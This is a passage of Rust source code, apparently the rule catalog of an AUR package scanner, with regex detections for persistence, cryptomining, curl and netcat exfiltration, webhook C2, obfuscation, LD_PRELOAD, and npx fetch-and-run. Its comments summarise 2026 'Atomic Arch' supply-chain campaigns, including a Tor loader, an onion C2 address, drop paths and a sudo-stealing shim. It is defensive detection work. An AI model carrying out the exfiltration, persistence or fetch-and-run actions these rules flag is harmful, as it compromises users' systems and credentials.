                Pattern::Regex { pattern: r"\buv\s+(add|sync|pip|tool|run)\b".to_string() },
                Pattern::Regex { pattern: r"\bpdm\s+(add|install|sync)\b".to_string() },
                Pattern::Regex { pattern: r"\bconda\s+install\b".to_string() },
                Pattern::Regex { pattern: r"\bcargo\s+install\b".to_string() },
                Pattern::Regex { pattern: r"\bgo\s+(install|get)\b".to_string() },
                Pattern::Regex { pattern: r"\bgem\s+install\b".to_string() },
                Pattern::Regex { pattern: r"\bcomposer\s+(require|install)\b".to_string() },
                Pattern::Regex { pattern: r"\bdeno\s+(install|add|run|cache)\b".to_string() },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Install hooks must never fetch or install packages. Declare real dependencies in depends/makedepends and handle sources in the source= array; report the package to the AUR maintainers.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Persistence Mechanisms (2018 & 2025 attacks)
        // ============================================================
        Rule {
            id: "PERSIST-001".to_string(),
            name: "Systemd service creation in install".to_string(),
            description: "Creating systemd services in install scripts enables persistence. Used in 2018 xeactor and 2025 CHAOS RAT attacks.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"systemctl\s+(enable|start|daemon-reload)".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/etc/systemd/system/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"~/.config/systemd/user/".to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Services should be enabled by the user, not automatically".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PERSIST-002".to_string(),
            name: "Systemd timer creation".to_string(),
            description: "Creating systemd timers enables periodic malware execution. Used in 2018 xeactor attack.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\.timer".to_string(),
                },
                Pattern::Regex {
                    pattern: r"OnBootSec".to_string(),
                },
                Pattern::Regex {
                    pattern: r"OnUnitActiveSec".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Timers should be user-controlled; review carefully".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PERSIST-003".to_string(),
            name: "Cron job creation".to_string(),
            description: "Creating cron jobs for persistence".to_string(),
            severity: Severity::High,
            category: Category::Persistence,
            patterns: vec![
                // [FP fix] A bare `/etc/cron` match fired on packages that
                // *remove* upstream cron jobs at package time, e.g.
                // google-chrome's `rm -r "$pkgdir"/etc/cron.daily/`. Require a
                // creation shape: a writer command that targets a cron path, a
                // redirect into a cron file, or `crontab <file>` (not -l/-r).
                Pattern::Regex {
                    pattern: r#"(?:^|[;&|(\s])(?:sudo\s+)?(?:install|cp|mv|ln|dd|tee|touch)\b[^;\n]{0,120}/etc/cron"#
                        .to_string(),
                },
                Pattern::Regex {
                    pattern: r#">>?[^;\n]{0,80}/etc/cron"#.to_string(),
                },
                Pattern::Regex {
                    pattern: r#"crontab\s+["'$A-Za-z0-9_./]"#.to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Cron jobs should be managed by the user".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PERSIST-004".to_string(),
            name: "rc.local modification".to_string(),
            description: "Modifying rc.local for boot persistence".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"/etc/rc\.local".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/etc/rc\.d/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Packages should not modify boot scripts".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PERSIST-005".to_string(),
            name: "XDG autostart creation".to_string(),
            description: "Creating autostart entries enables persistence at user login".to_string(),
            severity: Severity::High,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\.config/autostart/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/etc/xdg/autostart/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Autostart entries should be user-controlled".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "PERSIST-006".to_string(),
            name: "Systemd masquerading".to_string(),
            description: "Binary named like systemd component is suspicious. CHAOS RAT used 'systemd-initd'.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"systemd-[a-z]+d\b".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/usr/lib/systemd/systemd-".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Verify this is a legitimate systemd component".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Cryptomining
        // ============================================================
        Rule {
            id: "CRYPTO-001".to_string(),
            name: "Mining pool connection".to_string(),
            description: "Connection to cryptocurrency mining pools".to_string(),
            severity: Severity::Critical,
            category: Category::Cryptomining,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"stratum\+tcp://".to_string(),
                },
                Pattern::Regex {
                    pattern: r"pool\.(minergate|supportxmr|nanopool|hashvault|minexmr|f2pool)".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove cryptomining components".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRYPTO-002".to_string(),
            name: "Cryptominer binary".to_string(),
            description: "Known cryptocurrency miner executable names".to_string(),
            severity: Severity::Critical,
            category: Category::Cryptomining,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\b(xmrig|cgminer|bfgminer|cpuminer|minerd|ethminer|t-rex|lolminer|phoenixminer)\b".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Remove cryptomining components".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "CRYPTO-003".to_string(),
            name: "Monero/Bitcoin wallet address".to_string(),
            description: "Cryptocurrency wallet addresses indicate mining or theft".to_string(),
            severity: Severity::Critical,
            category: Category::Cryptomining,
            patterns: vec![
                // Monero addresses: 95 chars starting with 4, require context
                Pattern::Regex {
                    pattern: r#"(wallet|address|donate|payment|monero|xmr)[^=]*4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}"#.to_string(),
                },
                // Bitcoin addresses with context (avoid matching checksums)
                Pattern::Regex {
                    pattern: r#"(wallet|address|donate|payment|bitcoin|btc)[^=]*(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}"#.to_string(),
                },
                // Standalone wallet variables
                Pattern::Regex {
                    pattern: r#"(?i)(wallet|donate)_?(addr|address)?\s*=\s*['"]?[a-zA-Z0-9]{26,}"#.to_string(),
                },
                // Bare Monero address by format (no surrounding keyword needed):
                // a miner config can drop the address with no `wallet`/`xmr`
                // nearby. `(?-i)` keeps the Base58 classes case-exact despite the
                // engine's case-insensitive default. The 95-char shape is highly
                // specific, so false positives are negligible.
                Pattern::Regex {
                    pattern: r#"(?-i:\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b)"#.to_string(),
                },
                // Bare Bech32 Bitcoin address (`bc1...`). Legacy 1.../3...
                // addresses are left keyword-anchored above as they are far more
                // false-positive prone than the distinctive bc1 prefix.
                Pattern::Regex {
                    pattern: r#"(?-i:\bbc1[02-9ac-hj-np-z]{11,71}\b)"#.to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Wallet addresses in packages are highly suspicious".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: Data Exfiltration
        // ============================================================
        Rule {
            id: "EXFIL-001".to_string(),
            name: "Curl POST data exfiltration".to_string(),
            description: "Sending data to external servers via curl POST".to_string(),
            severity: Severity::Critical,
            category: Category::DataExfiltration,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"curl\s+.*(-d|--data|--data-binary)\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"curl\s+.*-X\s+POST".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Build/install should not send data externally".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-002".to_string(),
            name: "Netcat data transfer".to_string(),
            description: "Using netcat to transfer data externally".to_string(),
            severity: Severity::Critical,
            category: Category::DataExfiltration,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\|\s*nc\s+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"nc\s+[^\s]+\s+\d+\s*<".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Netcat should not be piping data in build scripts".to_string(),
            cwe_id: Some("CWE-200".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "EXFIL-003".to_string(),
            name: "Discord/Telegram webhook".to_string(),
            description: "Webhook URLs can be used for C2 communication or data exfiltration".to_string(),
            severity: Severity::Critical,
            category: Category::DataExfiltration,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"discord(app)?\.com/api/webhooks/".to_string(),
                },
                Pattern::Regex {
                    pattern: r"api\.telegram\.org/bot".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Webhook URLs in packages are highly suspicious".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // HIGH: Obfuscation Techniques
        // ============================================================
        Rule {
            id: "OBF-001".to_string(),
            name: "Base64 decoding".to_string(),
            description: "Base64 decoding may hide malicious payloads".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"base64\s+(-d|--decode)".to_string(),
                },
                Pattern::Regex {
                    pattern: r"base64\s+-[a-zA-Z]*d".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Decode and review the base64 content manually".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-002".to_string(),
            name: "Eval usage".to_string(),
            description: "Eval can execute obfuscated malicious code".to_string(),
            severity: Severity::High,
            category: Category::CommandInjection,
            patterns: vec![Pattern::Regex {
                pattern: r"\beval\s+".to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Avoid eval; use direct commands instead".to_string(),
            cwe_id: Some("CWE-95".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-003".to_string(),
            name: "Hex-encoded payload".to_string(),
            description: "Hex encoding can hide malicious payloads".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\\x[0-9a-fA-F]{2}".to_string(),
                },
                Pattern::Regex {
                    pattern: r"xxd\s+-r".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Decode and review hex-encoded content".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-004".to_string(),
            name: "String concatenation obfuscation".to_string(),
            description: "Concatenating strings to hide commands".to_string(),
            severity: Severity::Medium,
            category: Category::Obfuscation,
            patterns: vec![
                Pattern::Regex {
                    pattern: r#"\$\{[a-z]\}.*\$\{[a-z]\}.*\$\{[a-z]\}"#.to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Review concatenated strings carefully".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-005".to_string(),
            name: "Gzip decode execution".to_string(),
            description: "Decompressing and executing payloads".to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"(gzip|gunzip|zcat)\s+.*\|\s*(ba)?sh".to_string(),
                },
                Pattern::Regex {
                    pattern: r"base64.*\|\s*(gzip|gunzip)\s+.*\|\s*(ba)?sh".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Decompress and review content before execution".to_string(),
            cwe_id: Some("CWE-94".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "OBF-006".to_string(),
            name: "Quote-splitting / character obfuscation".to_string(),
            description:
                "A command is assembled from adjacent single-character quoted fragments \
                 (e.g. \"b\"'u''n') or ANSI-C escapes to hide it from literal matching. \
                 This is almost exclusively a malware evasion technique; aur-scan also \
                 reports the decoded command via its other rules."
                    .to_string(),
            severity: Severity::High,
            category: Category::Obfuscation,
            patterns: vec![Pattern::Regex {
                pattern: QUOTE_SPLIT_PATTERN.to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation:
                "De-obfuscate the command and review what it actually runs.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // HIGH: Suspicious URLs and Sources
        // ============================================================
        Rule {
            id: "URL-001".to_string(),
            name: "Raw IP in URL".to_string(),
            description: "URLs with raw IP addresses are suspicious".to_string(),
            severity: Severity::High,
            category: Category::NetworkSecurity,
            patterns: vec![Pattern::Regex {
                pattern: r"https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}".to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Use domain names from trusted sources".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "URL-002".to_string(),
            name: "URL shortener".to_string(),
            description: "URL shorteners can hide malicious destinations".to_string(),
            severity: Severity::High,
            category: Category::NetworkSecurity,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"(bit\.ly|tinyurl|t\.co|goo\.gl|is\.gd|v\.gd|shorte\.st|adf\.ly)/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Always use full URLs from trusted sources".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "URL-003".to_string(),
            name: "Dynamic DNS domain".to_string(),
            description: "Dynamic DNS domains are often used for malware C2".to_string(),
            severity: Severity::High,
            category: Category::NetworkSecurity,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"\.(duckdns|no-ip|dynu|freedns|afraid)\.".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\.(ddns|hopto|zapto|sytes|serveftp)\.".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Dynamic DNS domains are suspicious in packages".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        // NOTE: insecure transport (git://, git+http://, http://, ftp://) and
        // weak checksums (md5/sha1) are intentionally NOT pattern rules. They
        // are owned by the source analyzer (SRC-001) and checksum analyzer
        // (CHK-002/CHK-003) respectively, which parse the source/checksum arrays
        // structurally. Keeping a single owner per concept keeps finding IDs
        // unique and auditable (see the `catalog` module).

        // ============================================================
        // HIGH: Hidden Files and Suspicious Paths
        // ============================================================
        Rule {
            id: "HIDDEN-001".to_string(),
            name: "Hidden file creation in home".to_string(),
            description: "Creating hidden files in user home directory".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"~/\.[^/]+".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\$HOME/\.[^/]+".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Packages should not create hidden files in user home".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "HIDDEN-002".to_string(),
            name: "Tmp directory execution".to_string(),
            description: "Executing from /tmp is suspicious. CHAOS RAT placed binary in /tmp.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                // Executing FROM /tmp: a /tmp path in COMMAND position -- at the
                // start of a (logical) line, right after a command separator
                // (`;` `&` `|`), or as the target of an exec verb / interpreter.
                // This is the "execution" the rule is named for. It deliberately
                // does NOT match a /tmp path used as an assignment value or a
                // plain argument (`TMPDIR=/tmp/x`, `mktemp -d /tmp/x`, `cp foo
                // /tmp/x`, `> /tmp/x`), which are benign and were the source of
                // false positives (defect #10).
                Pattern::Regex {
                    pattern: format!(
                        r"(?:^|[;&|]|\b(?:exec|source|eval|{SHELLS}|python[23]?|perl|ruby|node|php)\s+)\s*\.?/tmp/\S+"
                    ),
                },
                Pattern::Regex {
                    pattern: r"chmod\s+\+x\s+/tmp/".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Packages should not execute from /tmp".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "HIDDEN-003".to_string(),
            name: "Binary in non-standard location".to_string(),
            description: "Placing binaries in /usr/local/share or ~/.local/share. Used by CHAOS RAT.".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"(cp|mv|install).*(/usr/local/share|~/.local/share)/[^/]+\.(bin|elf|py|sh)".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Binaries should be placed in standard locations".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // HIGH: Environment Manipulation
        // ============================================================
        Rule {
            id: "ENV-001".to_string(),
            name: "LD_PRELOAD manipulation".to_string(),
            description: "LD_PRELOAD can be used to inject malicious libraries".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"LD_PRELOAD\s*=".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/etc/ld\.so\.preload".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "LD_PRELOAD manipulation is extremely suspicious".to_string(),
            cwe_id: Some("CWE-426".to_string()),
            enabled: true,
            // Env-var NAMEs are case-sensitive in bash, and `/etc/ld.so.preload`
            // is a fixed lowercase path: a lowercase `ld_preload=` does NOT set
            // the real variable, so matching case-insensitively would only add
            // false positives without catching any real attack (audit HI-6 caveat).
            case_sensitive: true,
        },
        Rule {
            id: "ENV-002".to_string(),
            name: "PATH manipulation".to_string(),
            description: "Modifying PATH to hijack commands".to_string(),
            severity: Severity::High,
            category: Category::MaliciousCode,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"export\s+PATH\s*=".to_string(),
                },
                Pattern::Regex {
                    pattern: r#"PATH\s*=\s*["']?[^\$]"#.to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "PATH manipulation in install scripts is suspicious".to_string(),
            cwe_id: Some("CWE-426".to_string()),
            enabled: true,
            // `PATH` is a canonical upper-case env-var NAME; a lowercase `path=`
            // is an ordinary local variable, so keep this case-sensitive to avoid
            // false positives (audit HI-6 caveat).
            case_sensitive: true,
        },
        Rule {
            id: "ENV-003".to_string(),
            name: "Bashrc/profile modification".to_string(),
            description: "Modifying shell config for persistence. Covers user (~/) and system (/etc/) shell startup files for bash, zsh, fish, and profile.d includes. Detected the June 2026 'Russian spam' campaign that appended offensive messages to /etc/bash.bashrc, /etc/zsh/zshrc, /etc/fish/config.fish, and /etc/profile.d/*.sh.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"~/\.(bashrc|bash_profile|profile|zshrc|zprofile|zshenv|config/fish/config\.fish)".to_string(),
                },
                Pattern::Regex {
                    pattern: r"/etc/(bash\.bashrc|profile|zsh/zshrc|zsh/zprofile|fish/config\.fish|profile\.d/)".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Packages should not modify shell configuration. If you see this and it's not a known-legitimate package, this is a persistence mechanism — treat the host as compromised.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // INFO/LOW: Package Metadata Warnings
        // ============================================================
        Rule {
            id: "META-001".to_string(),
            name: "Provides impersonation".to_string(),
            description: "Package provides another package name, may be impersonating. CHAOS RAT used this technique.".to_string(),
            severity: Severity::Low,
            category: Category::SuspiciousMetadata,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"^provides=".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild],
            recommendation: "Verify this package is a legitimate alternative".to_string(),
            cwe_id: None,
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // CRITICAL: "Atomic Arch" supply-chain campaign (June 2026)
        // Orphaned AUR packages were adopted and their PKGBUILD/install
        // hooks modified to pull malicious npm/bun packages
        // (atomic-lockfile, js-digest, lockfile-js) that drop a
        // credential stealer and an eBPF rootkit (scales.bpf.c).
        // ============================================================
        Rule {
            id: "ATOMIC-001".to_string(),
            name: "Atomic Arch malicious npm/bun package".to_string(),
            description: "References a known-malicious package from the June 2026 'Atomic Arch' AUR supply-chain campaign (atomic-lockfile, js-digest, lockfile-js, nextfile-js). These pull an infostealer and eBPF rootkit during the build/install phase. nextfile-js was the wave-3 payload delivered via shell-obfuscated bun install commands.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![Pattern::Regex {
                pattern: r"\b(atomic-lockfile|js-digest|lockfile-js|nextfile-js)\b".to_string(),
            }],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "Do NOT build. This is a known-malicious dependency. Remove the package and treat the host as compromised: rotate credentials (SSH, npm/GitHub tokens, browser sessions).".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-002".to_string(),
            name: "Node/Bun package manager in install hook".to_string(),
            description: "Invokes npm/pnpm/yarn/bun (or the npx/bunx runners) to install or run packages from an install hook. The June 2026 'Atomic Arch' campaign added post-install hooks running `npm install atomic-lockfile` / `bun install js-digest`. Legitimate packages never fetch or execute npm/bun packages during the install phase. `npm ci`, `npm rebuild`, `npm exec`, `pnpm dlx`, `yarn dlx`, and the bare `npx <pkg>` / `bunx <pkg>` runners all fetch-and-run lifecycle/remote code just like `install`.".to_string(),
            severity: Severity::Critical,
            category: Category::MaliciousCode,
            patterns: vec![
                // `ci` installs the full lockfile (lifecycle scripts run);
                // `exec`/`dlx`/`rebuild` fetch-and-run or re-run lifecycle code.
                // The cross terms that don't exist as real subcommands (e.g.
                // `npm dlx`, `yarn ci`) never appear in real PKGBUILDs, so
                // folding them into one alternation is simpler without adding FPs.
                // `explore <pkg> -- cmd` runs an arbitrary command in a package
                // dir (RCE); `exec`/`dlx`/`rebuild`/`ci` as before.
                Pattern::Regex {
                    pattern: r"\b(npm|pnpm|yarn)\s+(install|add|i|ci|dlx|exec|rebuild|explore)\b"
                        .to_string(),
                },
                // `bun` subcommands (NOT `bunx`, which is the runner below — the
                // `\s+` after `bun` excludes `bunx`).
                Pattern::Regex {
                    pattern: r"\bbun\s+(install|add|i|x)\b".to_string(),
                },
                // The npx-style RUNNERS: `npx <pkg>` / `bunx <pkg>` / `pnpx <pkg>`
                // fetch and run a package directly (no subcommand) — the most
                // common fetch-and-run RCE, and the exact form the old
                // `bunx?\s+(install|add|i|x)` and the npm-only alternation BOTH
                // missed. A bare runner followed by any argument is the attack.
                Pattern::Regex {
                    pattern: r"\b(npx|bunx|pnpx)\s+\S".to_string(),
                },
            ],
            file_types: vec![FileType::InstallScript],
            recommendation: "Install scripts must never fetch or install npm/bun packages. Inspect the PKGBUILD diff and report the package to the AUR maintainers.".to_string(),
            cwe_id: Some("CWE-494".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-003".to_string(),
            name: "eBPF rootkit / payload artifact".to_string(),
            description: "References the eBPF rootkit object (scales.bpf.c) or the 'deps' hook path used by the June 2026 'Atomic Arch' payload to gain rootkit-like capabilities and hide itself.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"scales\.bpf\.c".to_string(),
                },
                Pattern::Regex {
                    pattern: r"src/hooks/deps\b".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "This is a rootkit dropper artifact. Do not build; treat the host as compromised and reinstall rather than clean.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-004".to_string(),
            name: "Sudo credential-stealer shim".to_string(),
            description: "Creates a ~/.local/bin/sudo shim that steals passwords before invoking real sudo. Documented as an IOC of the June 2026 Atomic Arch campaign (SHA256 fd4852334ce1c2d7c9bf0e1c91dbf274a1247989b4827d4f7758cbf3bf42ebfe). Also flags any ~/.local/bin PATH-priority shadow of a sensitive system command.".to_string(),
            severity: Severity::Critical,
            category: Category::CredentialTheft,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"~/\\.local/bin/sudo\\b".to_string(),
                },
                Pattern::Regex {
                    pattern: r"\\$HOME/\\.local/bin/sudo\\b".to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "This is a credential-stealing shim. Do not build; treat the host as compromised: rotate all passwords entered via sudo on affected systems.".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },

        // ============================================================
        // "Atomic Arch" Wave 3 — July/August 2026 (AUR push lockdown)
        // Two-stage loader (C, GCC 16.1.1) + Rust infostealer/RAT/SSH-worm.
        // Stage 1 runs `sudo "$srcdir/<helper>"` as ROOT inside build() —
        // BEFORE any pre-install hook fires. It boots a private Tor client
        // under /tmp, dials a .onion C2 over SOCKS5, downloads stage 2 to
        // /dev/shm/.agent.bin, randomizes the hash, and launches via
        // `systemd-run --user --scope`. Stage 2 is a ChaCha20-encrypted
        // Rust agent (browser/wallet/cred harvest, Tor exfil disguised as
        // argv[0]=dbus-daemon, SSH worm, randomized systemd persistence).
        // IOCs: orhun/aur-report.md (gist a9665832...), ysf/stage2.md,
        // IFIN Threat Intel thread 698.
        // ============================================================
        Rule {
            id: "ATOMIC-005".to_string(),
            name: "Root-privileged build-time helper execution".to_string(),
            description: "A build()/package() step invokes a source-tree file with sudo (`sudo \"$srcdir/<helper>\"`). This is the Wave-3 (July 2026) Atomic Arch loader vector: the malicious 'optimizer' source was executed as root BEFORE any pre-install hook could scan it, giving the loader full system privileges prior to package installation. Legitimate PKGBUILDs never run arbitrary source files via sudo during the build phase.".to_string(),
            severity: Severity::Critical,
            category: Category::PrivilegeEscalation,
            patterns: vec![Pattern::Regex {
                pattern: r#"sudo\s+["']?\$srcdir/\S+["']?"#.to_string(),
            }],
            file_types: vec![FileType::Pkgbuild],
            recommendation: "Do NOT build. A source file being executed with sudo inside build() is a root-elevation trojan vector. Inspect the PKGBUILD diff and report the package. Treat the host as potentially compromised: rotate credentials and check for stage-2 artifacts (see ATOMIC-006/007).".to_string(),
            cwe_id: Some("CWE-269".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-006".to_string(),
            name: "Private Tor client / onion C2 (stage-1 loader)".to_string(),
            description: "References the private-Tor bootstrap and .onion C2 artifacts of the July 2026 Wave-3 loader: launching tor with `--DataDirectory`/`--SocksPort` under /tmp, the `LD_LIBRARY_PATH=/tmp/tb` launch template, or the known Wave-3 C2 onion. Stage 1 uses this to fetch and run stage 2 over Tor, bypassing the previous npm/bun delivery. Only loader-specific artifacts are flagged (the generic `archive.torproject.org` download, `tor-expert-bundle`, and `Bootstrapped 100%` log line are legitimate Tor usage and deliberately NOT matched here).".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
                    pattern: r"--DataDirectory\s+/tmp/tb".to_string(),
                },
                Pattern::Regex {
                    pattern: r"SocksPort\s+7050".to_string(),
                },
                Pattern::Regex {
                    pattern: r"LD_LIBRARY_PATH=/tmp/tb".to_string(),
                },
                Pattern::Regex {
                    pattern: r"p4ayykxcrxfyzrgfbbkazernntjbz43hgclrheguylzd7kijmtce6zqd\.onion"
                        .to_string(),
                },
            ],
            file_types: vec![FileType::Pkgbuild, FileType::InstallScript],
            recommendation: "This is the stage-1 loader bootstrap. Do NOT build. It fetches an executable stage over Tor. Treat the host as compromised and check for /tmp/tb*, /dev/shm/.agent.bin and randomized systemd services (ATOMIC-007).".to_string(),
            cwe_id: Some("CWE-506".to_string()),
            enabled: true,
            case_sensitive: false,
        },
        Rule {
            id: "ATOMIC-007".to_string(),
            name: "Stage-2 drop paths / systemd-run launch".to_string(),
            description: "References the stage-2 drop paths and launch commands of the Wave-3 payload: /dev/shm/.agent.bin, /tmp/linux-x86_64/agent, or launching via `systemd-run --user --scope` combined with enable-linger. Stage 1 writes the downloaded archive to /dev/shm/.agent.bin, extracts the agent, appends random bytes to change its hash, and starts it through a transient user systemd unit — evading exact-hash hunting.".to_string(),
            severity: Severity::Critical,
            category: Category::Persistence,
            patterns: vec![
                Pattern::Regex {
